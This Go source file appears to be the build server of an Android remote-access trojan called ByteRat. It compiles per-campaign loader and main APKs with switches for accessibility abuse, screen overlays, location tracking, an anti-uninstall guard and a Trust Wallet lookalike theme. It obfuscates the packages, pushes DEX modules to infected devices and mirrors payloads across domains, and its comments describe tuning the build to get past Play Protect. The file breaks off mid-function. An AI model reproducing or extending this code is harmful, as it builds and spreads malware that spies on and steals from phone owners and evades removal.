package main

import (
	"bytes"
	"context"
	"crypto/rand"
	"crypto/sha256"
	_ "embed"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"image"
	"image/color"
	_ "image/jpeg"
	"image/png"
	"io"
	"log"
	mrand "math/rand"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"

	"golang.org/x/image/draw"
)

// Default campaign icon: ByteRat emblem, transparent and already padded.
//
//go:embed assets/default_avatar.png
var defaultAvatarPNG []byte

//go:embed assets/default_avatar_mono.png
var defaultAvatarMonoPNG []byte

// zipHeaderSpoofEnabled controls ProtectAntiLeak's ZIP local-header spoof.
//
// The spoof rewrites the local headers of AndroidManifest.xml, resources.arsc
// and classes.dex (fake ENCRYPTED flag + invalid method 20425) while leaving the
// central directory intact. It slows down static analysis, but Play Protect's
// verifier reads the local headers and fails the install session with
// INSTALL_FAILED_VERIFICATION_FAILURE ("Harmful app blocked"). Keep it off
// until a verifier-safe variant is proven; flip this to true to re-enable.
// Diagnosis and bisect: docs/operations/play-protect.md.
const zipHeaderSpoofEnabled = false

// zipHeaderSpoofArgs returns the ProtectAntiLeak flags for the current policy.
func zipHeaderSpoofArgs() []string {
	if zipHeaderSpoofEnabled {
		return nil
	}
	return []string{"--no-zip-header-spoof"}
}

type JobStatus string

const (
	StatusQueued  JobStatus = "queued"
	StatusRunning JobStatus = "running"
	StatusDone    JobStatus = "done"
	StatusError   JobStatus = "error"
)

const maxLogLines = 200

// Perms lists the special permissions main.apk will request from the user
// after installation (passed to Gradle as -PPERM_*=1/0).
type Perms struct {
	Notif     bool `json:"notif"`
	Access    bool `json:"access"`
	Overlay   bool `json:"overlay"`
	Location  bool `json:"location"`
	AutoGrant bool `json:"auto_grant"`
	// AntiUninstall is a behaviour flag, not a permission: it keeps the a11y
	// guard that cancels the uninstall dialog.
	AntiUninstall bool `json:"anti_uninstall"`
	// NetRescue re-enables Wi-Fi/mobile data through accessibility when the
	// device is offline (and leaves airplane mode if needed).
	NetRescue bool `json:"net_rescue"`
	// AutoDiag starts the diagnostic log on first launch (test phase only).
	AutoDiag bool `json:"auto_diag"`
}

type Job struct {
	ID           string
	Name         string
	CampaignID   string
	CampaignName string
	AppPackage   string
	VersionCode  int64
	WorkerNick   string
	AvatarPath   string
	AvatarName   string
	AvatarSize   int64
	WeightMB     int
	Perms        Perms
	UiTheme      string // "" = default, "trustwallet" = TW theme
	WebviewURL   string // "" = disabled; otherwise a URL opened by WebViewActivity on "Done"
	Lang         string // "ru" | "pt" | "en" | "eg" | "ar"
	AccessKey    string // "" = KeyAccessActivity accepts any non-empty value

	mu     sync.Mutex
	Status JobStatus
	Err    string
	log    strings.Builder
	lines  int
}

// logf appends a line to the job log, keeping the line count bounded.
func (j *Job) logf(format string, args ...any) {
	j.mu.Lock()
	defer j.mu.Unlock()
	fmt.Fprintf(&j.log, format+"\n", args...)
	j.lines += strings.Count(fmt.Sprintf(format, args...), "\n") + 1
	j.trimLogLocked()
}

func (j *Job) trimLogLocked() {
	if j.lines <= maxLogLines*2 {
		return
	}
	all := strings.Split(j.log.String(), "\n")
	if len(all) > maxLogLines {
		all = all[len(all)-maxLogLines:]
	}
	j.log.Reset()
	j.log.WriteString(strings.Join(all, "\n"))
	j.lines = len(all)
}

// logTail returns the last ~200 log lines. Called under j.mu.
func (j *Job) logTail() string {
	all := strings.Split(j.log.String(), "\n")
	if len(all) > maxLogLines {
		all = all[len(all)-maxLogLines:]
	}
	return strings.Join(all, "\n")
}

// jobWriter streams external command output into the job log.
type jobWriter struct{ j *Job }

func (w jobWriter) Write(p []byte) (int, error) {
	w.j.mu.Lock()
	defer w.j.mu.Unlock()
	w.j.log.Write(p)
	w.j.lines += strings.Count(string(p), "\n")
	w.j.trimLogLocked()
	return len(p), nil
}

type Builder struct {
	queue      chan *Job
	jobsMu     sync.Mutex
	jobs       map[string]*Job
	cfg        *ConfigStore
	hub        *Hub
	campaigns  *CampaignStore
	projectDir string
	serverDir  string
}

func NewBuilder(cfg *ConfigStore, hub *Hub, campaigns *CampaignStore) *Builder {
	serverDir, err := filepath.Abs(".")
	if err != nil {
		log.Fatalf("could not determine the server directory: %v", err)
	}
	projectDir := findProjectDir(serverDir)
	log.Printf("project root: %s", projectDir)
	b := &Builder{
		queue:      make(chan *Job, 16),
		jobs:       make(map[string]*Job),
		cfg:        cfg,
		hub:        hub,
		campaigns:  campaigns,
		projectDir: projectDir,
		serverDir:  serverDir,
	}
	go b.worker()
	return b
}

// findProjectDir locates the project root by gradlew.bat, walking up from
// the cwd and then from the executable directory, so the server can start
// from any directory.
func findProjectDir(start string) string {
	if dir := findUpwards(start, "gradlew.bat"); dir != "" {
		return dir
	}
	if exe, err := os.Executable(); err == nil {
		if dir := findUpwards(filepath.Dir(exe), "gradlew.bat"); dir != "" {
			return dir
		}
	}
	return start
}

func findUpwards(start, marker string) string {
	dir := start
	for i := 0; i < 6; i++ {
		if _, err := os.Stat(filepath.Join(dir, marker)); err == nil {
			return dir
		}
		parent := filepath.Dir(dir)
		if parent == dir {
			return ""
		}
		dir = parent
	}
	return ""
}

func (b *Builder) Submit(name, workerNick, avatarPath, avatarName string, avatarSize int64, uiTheme, webviewURL, lang string, weightMB int, perms Perms, campaign *Campaign, versionCode int64, accessKey string) *Job {
	id := time.Now().Format("20060102-150405") + "-" + randHex(4)
	j := &Job{ID: id, Name: name, WorkerNick: workerNick, CampaignID: campaign.ID, CampaignName: campaign.Name, AppPackage: campaign.Package, VersionCode: versionCode, AvatarPath: avatarPath, AvatarName: avatarName, AvatarSize: avatarSize, WeightMB: weightMB, Perms: perms, UiTheme: uiTheme, WebviewURL: webviewURL, Lang: lang, AccessKey: accessKey, Status: StatusQueued}
	b.jobsMu.Lock()
	b.jobs[id] = j
	b.jobsMu.Unlock()
	j.logf("==> Compilação na fila (id=%s, name=%q, campaign=%s/%s, pkg=%s, versionCode=%d, worker=%q, tema=%q, webview=%q, lang=%q, peso=+%d MB, permissões: notif=%v access=%v overlay=%v location=%v auto_grant=%v anti_uninstall=%v net_rescue=%v)",
		id, name, campaign.ID, campaign.Name, campaign.Package, versionCode, workerNick, uiTheme, webviewURL, lang, weightMB, perms.Notif, perms.Access, perms.Overlay, perms.Location, perms.AutoGrant,
		perms.AntiUninstall, perms.NetRescue)
	if accessKey != "" {
		j.logf("    chave de acesso: %q", accessKey)
	}
	if avatarPath != "" {
		j.logf("    avatar upload accepted: %q (%d bytes)", avatarName, avatarSize)
	} else {
		j.logf("    avatar upload missing: using generated default icon")
	}
	b.queue <- j
	return j
}

func (b *Builder) Get(id string) *Job {
	b.jobsMu.Lock()
	defer b.jobsMu.Unlock()
	return b.jobs[id]
}

func b01(v bool) string {
	if v {
		return "1"
	}
	return "0"
}

func randHex(n int) string {
	buf := make([]byte, n)
	if _, err := rand.Read(buf); err != nil {
		return fmt.Sprintf("%d", time.Now().UnixNano())
	}
	return hex.EncodeToString(buf)
}

func (b *Builder) worker() {
	for j := range b.queue {
		func() {
			defer func() {
				if r := recover(); r != nil {
					j.logf("==> PANICO: %v", r)
					b.setStatus(j, StatusError, fmt.Sprintf("pânico interno: %v", r))
				}
			}()
			b.run(j)
		}()
	}
}

// randomLoaderPackage generates a valid 10-character Android package
// (the same length as the original "com.bytrat.core", required by protect_apk.py
// for binary renaming). Format: <a>.<bb>.<ccccc>.
func randomLoaderPackage() string {
	letters := func(n int) string {
		b := make([]byte, n)
		for i := range b {
			b[i] = byte('a' + mrand.Intn(26))
		}
		return string(b)
	}
	return letters(1) + "." + letters(2) + "." + letters(5)
}

func (b *Builder) setStatus(j *Job, status JobStatus, errMsg string) {
	j.mu.Lock()
	j.Status = status
	j.Err = errMsg
	j.mu.Unlock()
}

// gradleMu serializes Gradle runs: APK and DEX builds share app/build and
// app/src dirs, so two concurrent runs produce cross-build artifacts.
var gradleMu sync.Mutex

// CampaignBusy reports whether a build for this campaign is still running.
func (b *Builder) CampaignBusy(campaignID string) bool {
	b.jobsMu.Lock()
	defer b.jobsMu.Unlock()
	for _, j := range b.jobs {
		j.mu.Lock()
		busy := j.CampaignID == campaignID && (j.Status == StatusQueued || j.Status == StatusRunning)
		j.mu.Unlock()
		if busy {
			return true
		}
	}
	return false
}

func (b *Builder) run(j *Job) {
	gradleMu.Lock()
	defer gradleMu.Unlock()
	pruneBuilds(b.serverDir, 50)
	b.setStatus(j, StatusRunning, "")
	if err := b.build(j); err != nil {
		j.logf("==> ERRO: %v", err)
		b.setStatus(j, StatusError, err.Error())
		return
	}
	b.campaigns.MarkBuilt(j.CampaignID)
	b.setStatus(j, StatusDone, "")
	j.logf("==> Compilação concluída com sucesso (campanha %s, versionCode %d)", j.CampaignName, j.VersionCode)
}

func (b *Builder) build(j *Job) error {
	outDir := filepath.Join(b.serverDir, "builds", j.ID)
	if err := os.MkdirAll(outDir, 0755); err != nil {
		return err
	}

	// Step 1: prepare the resource overlay
	j.logf("==> Etapa 1: preparando recursos (ícone)")
	if err := b.prepareOverlay(j); err != nil {
		return fmt.Errorf("etapa 1: %w", err)
	}

	campaign := b.campaigns.Get(j.CampaignID)
	if campaign == nil {
		return fmt.Errorf("campanha %q não encontrada", j.CampaignID)
	}
	keyPath := b.campaigns.KeyPath(campaign.ID)
	if _, err := os.Stat(keyPath); err != nil {
		return fmt.Errorf("keystore da campanha ausente (%s): %w", keyPath, err)
	}
	j.logf("    campanha: %s (%s) · pacote %s · chave %s", campaign.Name, campaign.ID, campaign.Package, keyPath)

	// Step 2: Gradle build. The loader package is generated in advance: protect
	// keeps it (--keep-package), and main bakes it in as the broadcast target
	// used to disable the VPN.
	loaderPkg, err := b.campaigns.EnsureLoaderPackage(j.CampaignID)
	if err != nil {
		return fmt.Errorf("pacote do loader: %w", err)
	}
	buildVersionCode := strconv.FormatInt(j.VersionCode, 10)
	j.logf("==> Etapa 2: compilando APK via Gradle (pacote do loader: %s, versionCode: %s)", loaderPkg, buildVersionCode)

	// Remove old APKs from the Gradle cache before building: if the build partly fails,
	// findNewestApk must not pick up an artifact from a previous run.
	for _, pattern := range []string{
		"app/build/outputs/apk/loader/release/*.apk",
		"app/build/outputs/apk/app/release/*.apk",
	} {
		if matches, err := filepath.Glob(filepath.Join(b.projectDir, filepath.FromSlash(pattern))); err == nil {
			for _, m := range matches {
				_ = os.Remove(m)
			}
		}
	}

	// Write the name to a file to work around Windows encoding limits when passing
	// Unicode strings through the command line. The file lives in the per-build outDir.
	appNameFile := filepath.Join(outDir, "app_name.txt")
	if err := os.WriteFile(appNameFile, []byte(j.Name), 0644); err != nil {
		return fmt.Errorf("gravar arquivo app_name: %w", err)
	}
	workerNick := sanitizeForGradle(j.WorkerNick)

	theme := j.UiTheme
	if theme == "" {
		theme = "default"
	}
	buildCfg := b.cfg.Get()
	// The first domain in Domains (not equal to PublicURL) is the loader mirror
	mirrorURL := ""
	publicURLNorm := strings.TrimRight(buildCfg.PublicURL, "/")
	for _, d := range buildCfg.Domains {
		if strings.TrimRight(d, "/") != publicURLNorm {
			mirrorURL = d
			break
		}
	}
	gradleArgs := []string{
		"assembleLoaderRelease", "assembleAppRelease",
		"-PSERVER_URL=" + buildCfg.PublicURL,
		"-PMIRROR_URL=" + mirrorURL,
		"-PAPP_NAME_FILE=" + appNameFile,
		"-PLOADER_PKG=" + loaderPkg,
		"-PAPP_PKG=" + campaign.Package,
		"-PRELEASE_STORE_FILE=" + keyPath,
		"-PRELEASE_STORE_PASS=" + campaign.KeyPass,
		"-PRELEASE_KEY_ALIAS=" + campaign.KeyAlias,
		"-PRELEASE_KEY_PASS=" + campaign.KeyPass,
		"-PBUILD_VERSION_CODE=" + buildVersionCode,
		"-PMAIN_CERT_SHA256=" + campaign.CertSHA256,
		"-PBUILD_JOB_ID=" + j.ID,
		"-PPERM_NOTIF=" + b01(j.Perms.Notif),
		"-PPERM_ACCESS=" + b01(j.Perms.Access),
		"-PPERM_OVERLAY=" + b01(j.Perms.Overlay),
		"-PPERM_LOCATION=" + b01(j.Perms.Location),
		"-PAUTO_GRANT=" + b01(j.Perms.AutoGrant),
		"-PANTI_UNINSTALL=" + b01(j.Perms.AntiUninstall),
		"-PNET_RESCUE=" + b01(j.Perms.NetRescue),
		"-PAUTO_DIAG=" + b01(j.Perms.AutoDiag),
		"-PUI_THEME=" + theme,
		"-PWEBVIEW_URL=" + j.WebviewURL,
		"-PLANG=" + j.Lang,
		"-PACCESS_KEY=" + j.AccessKey,
		"--no-daemon", "--no-configuration-cache", "--no-build-cache",
	}
	if workerNick != "" {
		gradleArgs = append(gradleArgs, "-PWORKER_NICK="+workerNick)
	}
	// Write local.properties so Gradle finds the SDK regardless of what's on disk.
	// ANDROID_HOME env alone is not always enough — local.properties sdk.dir takes precedence.
	if ah := detectAndroidHome(); ah != "" {
		localProps := filepath.Join(b.projectDir, "local.properties")
		sdkLine := "sdk.dir=" + strings.ReplaceAll(ah, `\`, `\\`) + "\n"
		_ = os.WriteFile(localProps, []byte(sdkLine), 0644)
		j.logf("    local.properties: sdk.dir=%s", ah)
	}

	// Windows uses cmd /c gradlew.bat; Unix runs the shell script through sh
	// because the checkout may not carry the executable bit. The .bat file also
	// exists on Linux checkouts, so the decision is by OS, not by file presence.
	gradlew := filepath.Join(b.projectDir, "gradlew")
	gradleCmd := "sh"
	gradleCmdArgs := append([]string{gradlew}, gradleArgs...)
	if runtime.GOOS == "windows" {
		gradlew = filepath.Join(b.projectDir, "gradlew.bat")
		gradleCmd = "cmd"
		gradleCmdArgs = append([]string{"/c", gradlew}, gradleArgs...)
	}
	if err := b.runCmd(j, gradleCmd, gradleCmdArgs...); err != nil {
		return fmt.Errorf("etapa 2 (gradle): %w", err)
	}

	// Step 2b: build the DEX module and push it to devices automatically.
	// local.properties with sdk.dir was written above, so buildDex picks it up.
	j.logf("==> Etapa 2b: compilando módulo DEX")
	if dexLog, dexErr := buildDex(readDexSource(), false); dexErr != nil {
		// Do not abort the main build: the DEX module is optional.
		j.logf("    DEX: erro de compilação: %v", dexErr)
		if dexLog != "" {
			j.logf("    DEX gradle log:\n%s", dexLog)
		}
	} else {
		online, queued, _ := b.hub.BroadcastDex()
		j.logf("    DEX enviado: online=%d, na fila=%d", online, queued)
	}

	// Step 3: locate the built APKs
	j.logf("==> Etapa 3: localizando APKs compilados")
	loaderApk, err := b.findNewestApk("app/build/outputs/apk/loader/release/*.apk")
	if err != nil {
		return fmt.Errorf("etapa 3 (loader): %w", err)
	}
	mainApk, err := b.findNewestApk("app/build/outputs/apk/app/release/*.apk")
	if err != nil {
		return fmt.Errorf("etapa 3 (main): %w", err)
	}
	j.logf("    loader: %s", loaderApk)
	j.logf("    main:   %s", mainApk)

	// Step 4: protect loader.apk — the package was already randomized by Gradle
	// (applicationId=loaderPkg); skip binary renaming because it would rename
	// manifest components but not DEX classes → ClassNotFoundException.
	j.logf("==> Etapa 4: protegendo loader.apk")
	loaderProtectArgs := []string{
		"ProtectAntiLeak/protect_apk.py",
		"-i", loaderApk,
		"-o", filepath.Join(outDir, "loader.apk"),
		"--keystore", keyPath,
		"--key-alias", campaign.KeyAlias,
		"--key-pass", campaign.KeyPass,
		"--keep-package",
		"--no-reference",
		"--dex-debug",
		"--strict-key",
	}
	// Loader keeps cosmetic packing off. With decoys, fake DEX names, META-INF
	// spam, the name bomb, DEX rewrite and random padding the cloud verifier
	// flagged the loader as "possibly harmful" on a real device; stripping them
	// cleared the warning (2026-12-03). The main APK keeps the full packing.
	// Functional surgery (signing, v1-v3, hash pinning) stays untouched.
	loaderProtectArgs = append(loaderProtectArgs,
		"--no-decoys", "--no-stuff-block", "--no-fake-dex",
		"--no-metainf-spam", "--no-long-name", "--no-dex-obfuscate",
	)
	loaderProtectArgs = append(loaderProtectArgs, zipHeaderSpoofArgs()...)
	if j.WeightMB > 0 {
		weightBytes := j.WeightMB << 20
		j.logf("    adicionando peso: %d MB de padding", j.WeightMB)
		loaderProtectArgs = append(loaderProtectArgs,
			"--max-random-weight", strconv.Itoa(weightBytes),
			"--target-random-weight", strconv.Itoa(weightBytes))
	} else {
		loaderProtectArgs = append(loaderProtectArgs, "--max-random-weight", "0")
	}
	if err := b.runCmd(j, pythonBin(), loaderProtectArgs...); err != nil {
		return fmt.Errorf("etapa 4: %w", err)
	}

	// Step 5: protect main.apk — keep the package: the loader opens main by package name.
	j.logf("==> Etapa 5: protegendo main.apk")
	mainProtectArgs := []string{
		"ProtectAntiLeak/protect_apk.py",
		"-i", mainApk,
		"-o", filepath.Join(outDir, "main.apk"),
		"--keystore", keyPath,
		"--key-alias", campaign.KeyAlias,
		"--key-pass", campaign.KeyPass,
		"--keep-package",
		"--no-reference",
		"--strict-key",
		"--max-random-weight", strconv.Itoa(mrand.Intn(1 << 20)),
	}
	mainProtectArgs = append(mainProtectArgs, zipHeaderSpoofArgs()...)
	if err := b.runCmd(j, pythonBin(), mainProtectArgs...); err != nil {
		return fmt.Errorf("etapa 5: %w", err)
	}

	// The distributable artifacts must be signed by the campaign key and carry
	// v1 + v2 + v3. A mismatch now is cheaper than installing an APK that can
	// never be updated.
	apksigner, err := findAPKSigner()
	if err != nil {
		return fmt.Errorf("verificação de assinatura: %w", err)
	}
	for _, name := range []string{"loader.apk", "main.apk"} {
		if err := VerifyAPKSignature(apksigner, filepath.Join(outDir, name), campaign.ID, campaign.CertSHA256); err != nil {
			return fmt.Errorf("assinatura de %s: %w", name, err)
		}
	}
	certShort := campaign.CertSHA256
	if len(certShort) > 16 {
		certShort = certShort[:16]
	}
	j.logf("    assinatura verificada: v1+v2+v3 · cert %s", certShort)

	// Signature alone does not prove the artifact matches the campaign: a bad
	// overlay or Gradle cache could still ship the wrong package, versionCode or
	// label. Check the signed manifests before anything is published.
	aapt, err := findAAPT()
	if err != nil {
		return fmt.Errorf("verificação de identidade: %w", err)
	}
	j.logf("==> Etapa 5b: conferindo identidade dos APKs")
	for _, check := range []struct {
		file    string
		pkg     string
		version string
		label   string
	}{
		{"loader.apk", loaderPkg, "", ""},
		{"main.apk", campaign.Package, buildVersionCode, j.Name},
	} {
		if err := VerifyAPKIdentity(aapt, filepath.Join(outDir, check.file), check.pkg, check.version, check.label); err != nil {
			return fmt.Errorf("identidade de %s: %w", check.file, err)
		}
	}
	j.logf("    identidade conferida: pacote, versionCode e nome")

	mainSHA, err := sha256File(filepath.Join(outDir, "main.apk"))
	if err != nil {
		return fmt.Errorf("sha256 do main.apk: %w", err)
	}

	// Bind the published artifact to the tree that produced it before anything
	// leaves outDir. Missing inputs degrade to "unknown" instead of aborting.
	prov, err := collectProvenance(b.projectDir, outDir, buildVersionCode, campaign.CertSHA256)
	if err != nil {
		return fmt.Errorf("proveniência do build: %w", err)
	}
	commitShort := prov.Commit
	if len(commitShort) > 12 {
		commitShort = commitShort[:12]
	}
	j.logf("    proveniência: commit %s · dirty=%v", commitShort, prov.Dirty)

	// Write meta.json before mirroring so step 5b can send it
	meta := map[string]any{
		"sha256":        mainSHA,
		"name":          j.Name,
		"worker_nick":   j.WorkerNick,
		"built_at":      time.Now().Format(time.RFC3339),
		"version_code":  buildVersionCode,
		"campaign_id":   campaign.ID,
		"campaign_name": campaign.Name,
		"package":       campaign.Package,
		"cert_sha256":   campaign.CertSHA256,
		"avatar_used":   j.AvatarPath != "",
		"avatar_name":   j.AvatarName,
		"avatar_size":   j.AvatarSize,
		"perms":         j.Perms,
		"ui_theme":      j.UiTheme,
		"webview_url":   j.WebviewURL,
		"provenance":    prov,
	}
	metaBytes, _ := json.MarshalIndent(meta, "", "  ")
	if err := os.WriteFile(filepath.Join(outDir, "meta.json"), metaBytes, 0644); err != nil {
		return fmt.Errorf("meta.json: %w", err)
	}

	// Step 5b: mirror main.apk + meta.json to Domains servers (except self)
	cfg := b.cfg.Get()
	selfURL := strings.TrimRight(cfg.PublicURL, "/")
	var mirrorTargets []string
	for _, d := range cfg.Domains {
		if strings.TrimRight(d, "/") != selfURL {
			mirrorTargets = append(mirrorTargets, d)
		}
	}
	if len(mirrorTargets) > 0 {
		// Generate the key here if missing (fallback: startup generation may have failed)
		mirrorKey := cfg.MirrorKey
		if mirrorKey == "" {
			mirrorKey = randHex(16)
			if err := b.cfg.SetMirrorKey(mirrorKey); err != nil {
				j.logf("    aviso: não foi possível salvar mirror_key: %v", err)
			}
		}
		j.logf("==> Etapa 5b: espelhando → %d servidor(es)", len(mirrorTargets))
		mainApkPath := filepath.Join(outDir, "main.apk")
		metaPath := filepath.Join(outDir, "meta.json")
		for _, mirror := range mirrorTargets {
			if effective, err := b.peerSync(mirror, mirrorKey); err != nil {
				j.logf("    espelho %s: sincronização da chave: %v", mirror, err)
			} else {
				mirrorKey = effective
			}
			if err := b.mirrorFile(mirror, j.ID, mainApkPath, "main.apk", mirrorKey, j.Name); err != nil {
				j.logf("    espelho %s: main.apk ERRO: %v", mirror, err)
			} else {
				j.logf("    espelho %s: main.apk OK", mirror)
			}
			if err := b.mirrorFile(mirror, j.ID, metaPath, "meta.json", mirrorKey, ""); err != nil {
				j.logf("    espelho %s: meta.json ERRO: %v", mirror, err)
			} else {
				j.logf("    espelho %s: meta.json OK", mirror)
			}
		}
	}

	// Step 6: publish main.apk, loader.apk and meta.json
	j.logf("==> Etapa 6: publicando resultados")
	if err := copyFile(filepath.Join(outDir, "main.apk"), filepath.Join(b.serverDir, "public", "main.apk")); err != nil {
		return fmt.Errorf("etapa 6 (cópia do main): %w", err)
	}
	if err := copyFile(filepath.Join(outDir, "loader.apk"), filepath.Join(b.serverDir, "public", "loader.apk")); err != nil {
		return fmt.Errorf("etapa 6 (cópia do loader): %w", err)
	}
	if err := copyFile(filepath.Join(outDir, "provenance.json"), filepath.Join(b.serverDir, "public", "provenance.json")); err != nil {
		return fmt.Errorf("etapa 6 (cópia da proveniência): %w", err)
	}
	// Step 7: done
	j.logf("==> Etapa 7: finalizando")
	return nil
}

func (b *Builder) prepareOverlay(j *Job) error {
	resDir := filepath.Join(b.projectDir, "app", "src", "overlay", "res")
	if err := os.RemoveAll(resDir); err != nil {
		return err
	}
	if err := os.MkdirAll(resDir, 0755); err != nil {
		return err
	}
	usingDefault := j.AvatarPath == ""
	if usingDefault {
		j.logf("    avatar não definido — usando o ícone ByteRat")
		defaultAvatarPath := filepath.Join(resDir, "default_avatar.png")
		if err := os.WriteFile(defaultAvatarPath, defaultAvatarPNG, 0644); err != nil {
			return err
		}
		j.AvatarPath = defaultAvatarPath
	}
	defer os.Remove(j.AvatarPath)

	f, err := os.Open(j.AvatarPath)
	if err != nil {
		return err
	}
	img, _, err := image.Decode(f)
	f.Close()
	if err != nil {
		return fmt.Errorf("não foi possível decodificar o avatar: %w", err)
	}

	dst := image.NewNRGBA(image.Rect(0, 0, 512, 512))
	draw.CatmullRom.Scale(dst, dst.Bounds(), img, img.Bounds(), draw.Over, nil)

	mipmapDir := filepath.Join(resDir, "mipmap-nodpi")
	if err := os.MkdirAll(mipmapDir, 0755); err != nil {
		return err
	}
	// Adaptive foreground: content must stay inside the 66dp safe zone of the
	// 108dp canvas, so the avatar is drawn at ~59% and centered on transparency.
	foreground := image.NewNRGBA(image.Rect(0, 0, 512, 512))
	const fgSize = 300
	fgRect := image.Rect((512-fgSize)/2, (512-fgSize)/2, (512+fgSize)/2, (512+fgSize)/2)
	draw.CatmullRom.Scale(foreground, fgRect, dst, dst.Bounds(), draw.Over, nil)
	if err := writePNG(filepath.Join(mipmapDir, "avatar.png"), foreground); err != nil {
		return err
	}

	// Monochrome layer for themed icons (Android 13+). Custom avatars usually
	// have no alpha silhouette, so only the default brand icon ships one.
	if usingDefault {
		monoImg, _, err := image.Decode(bytes.NewReader(defaultAvatarMonoPNG))
		if err == nil {
			mono := image.NewNRGBA(image.Rect(0, 0, 512, 512))
			draw.CatmullRom.Scale(mono, fgRect, monoImg, monoImg.Bounds(), draw.Over, nil)
			if err := writePNG(filepath.Join(mipmapDir, "avatar_mono.png"), mono); err != nil {
				return err
			}
		}
	}

	// Adaptive icon XML for Android 8.0+ (API 26+).
	// The protection script excludes launcher and avatar from aapt2 shorten-resource-paths,
	// so paths and extensions survive and the launcher inflates the XML correctly.
	anydpiDir := filepath.Join(resDir, "mipmap-anydpi-v26")
	if err := os.MkdirAll(anydpiDir, 0755); err != nil {
		return err
	}
	adaptiveIconXML := `<?xml version="1.0" encoding="utf-8"?>
<adaptive-icon xmlns:android="http://schemas.android.com/apk/res/android">
    <background android:drawable="@color/ic_bg" />
    <foreground android:drawable="@mipmap/avatar" />
`
	if usingDefault {
		adaptiveIconXML += "    <monochrome android:drawable=\"@mipmap/avatar_mono\" />\n"
	}
	adaptiveIconXML += "</adaptive-icon>\n"
	if err := os.WriteFile(filepath.Join(anydpiDir, "ic_launcher.xml"), []byte(adaptiveIconXML), 0644); err != nil {
		return err
	}
	if err := os.WriteFile(filepath.Join(anydpiDir, "ic_launcher_round.xml"), []byte(adaptiveIconXML), 0644); err != nil {
		return err
	}

	bg := color.NRGBA{R: 0x05, G: 0x05, B: 0x07, A: 0xFF}

	// Legacy density bitmaps: some launchers resolve the icon through a
	// density bucket (getDrawableForDensity) and ignore the adaptive XML,
	// showing the default mipmap-*/ic_launcher.webp from main/res
	// (the robot on a teal grid). Override those resources with the rendered avatar.
	for _, d := range []struct {
		dir  string
		size int
	}{
		{"mipmap-mdpi", 48},
		{"mipmap-hdpi", 72},
		{"mipmap-xhdpi", 96},
		{"mipmap-xxhdpi", 144},
		{"mipmap-xxxhdpi", 192},
	} {
		dir := filepath.Join(resDir, d.dir)
		if err := os.MkdirAll(dir, 0755); err != nil {
			return err
		}
		if err := writePNG(filepath.Join(dir, "ic_launcher.png"), renderLauncherIcon(dst, d.size, false, bg)); err != nil {
			return err
		}
		if err := writePNG(filepath.Join(dir, "ic_launcher_round.png"), renderLauncherIcon(dst, d.size, true, bg)); err != nil {
			return err
		}
	}

	const colors = `<?xml version="1.0" encoding="utf-8"?>
<resources><color name="ic_bg">#050507</color></resources>
`
	valuesDir := filepath.Join(resDir, "values")
	if err := os.MkdirAll(valuesDir, 0755); err != nil {
		return err
	}
	if err := os.WriteFile(filepath.Join(valuesDir, "colors.xml"), []byte(colors), 0644); err != nil {
		return err
	}
	// Invalidate Gradle's incremental resource compilation state so the
	// resource tasks always re-run when the overlay contents change.
	for _, rel := range []string{
		"app/build/intermediates/packaged_res",
		"app/build/intermediates/processed_res",
		"app/build/intermediates/compiled_file_map",
		"app/build/intermediates/merged_res",
		"app/build/intermediates/res/release",
		"app/build/intermediates/incremental/loaderRelease",
		"app/build/intermediates/incremental/appRelease",
		"app/build/intermediates/incremental/processLoaderReleaseResources",
		"app/build/intermediates/incremental/processAppReleaseResources",
	} {
		_ = os.RemoveAll(filepath.Join(b.projectDir, filepath.FromSlash(rel)))
	}
	j.logf("    avatar processado (ícones de launcher bitmap para todas as densidades)")
	return nil
}

// renderLauncherIcon renders the legacy icon: avatar full-bleed over the background,
// with a round mask for the round variant (transparent corners, as usual).
func renderDefaultAvatar() image.Image {
	const size = 512
	img := image.NewNRGBA(image.Rect(0, 0, size, size))
	for y := 0; y < size; y++ {
		for x := 0; x < size; x++ {
			r := uint8(0x10 + x*0x20/size)
			g := uint8(0x16 + y*0x18/size)
			b := uint8(0x2A + (x+y)*0x20/(size*2))
			img.SetNRGBA(x, y, color.NRGBA{R: r, G: g, B: b, A: 0xFF})
		}
	}
	cx, cy := size/2, size/2
	for y := 0; y < size; y++ {
		for x := 0; x < size; x++ {
			dx, dy := x-cx, y-cy
			if dx*dx+dy*dy < 170*170 {
				img.SetNRGBA(x, y, color.NRGBA{R: 0x32, G: 0xD3, B: 0xB5, A: 0xFF})
			}
			if dx*dx+dy*dy < 104*104 {
				img.SetNRGBA(x, y, color.NRGBA{R: 0xF8, G: 0xFA, B: 0xFC, A: 0xFF})
			}
			if x > 150 && x < 362 && y > 226 && y < 286 {
				img.SetNRGBA(x, y, color.NRGBA{R: 0x10, G: 0x16, B: 0x2A, A: 0xFF})
			}
			if y > 150 && y < 362 && x > 226 && x < 286 {
				img.SetNRGBA(x, y, color.NRGBA{R: 0x10, G: 0x16, B: 0x2A, A: 0xFF})
			}
		}
	}
	return img
}

func renderLauncherIcon(src image.Image, size int, round bool, bg color.NRGBA) *image.NRGBA {
	icon := image.NewNRGBA(image.Rect(0, 0, size, size))
	draw.Draw(icon, icon.Bounds(), image.NewUniform(bg), image.Point{}, draw.Src)
	// Legacy launchers show the bitmap as-is, so add ~11% padding to keep the
	// emblem clear of the mask on every launcher shape.
	inner := int(float64(size) * 0.78)
	rect := image.Rect((size-inner)/2, (size-inner)/2, (size+inner)/2, (size+inner)/2)
	draw.CatmullRom.Scale(icon, rect, src, src.Bounds(), draw.Over, nil)
	if !round {
		return icon
	}
	mask := image.NewAlpha(icon.Bounds())
	c := float64(size) / 2
	for y := 0; y < size; y++ {
		for x := 0; x < size; x++ {
			dx, dy := float64(x)+0.5-c, float64(y)+0.5-c
			if dx*dx+dy*dy <= c*c {
				mask.SetAlpha(x, y, color.Alpha{A: 0xFF})
			}
		}
	}
	out := image.NewNRGBA(icon.Bounds())
	draw.DrawMask(out, out.Bounds(), icon, image.Point{}, mask, image.Point{}, draw.Src)
	return out
}

func sha256File(path string) (string, error) {
	f, err := os.Open(path)
	if err != nil {
		return "", err
	}
	defer f.Close()
	h := sha256.New()
	if _, err := io.Copy(h, f); err != nil {
		return "", err
	}
	return hex.EncodeToString(h.Sum(nil)), nil
}

func writePNG(path string, img image.Image) error {
	out, err := os.Create(path)
	if err != nil {
		return err
	}
	defer out.Close()
	return png.Encode(out, img)
}

// redactArgs hides the values of signing-password flags in the job log.
func redactArgs(args []string) []string {
	out := append([]string(nil), args...)
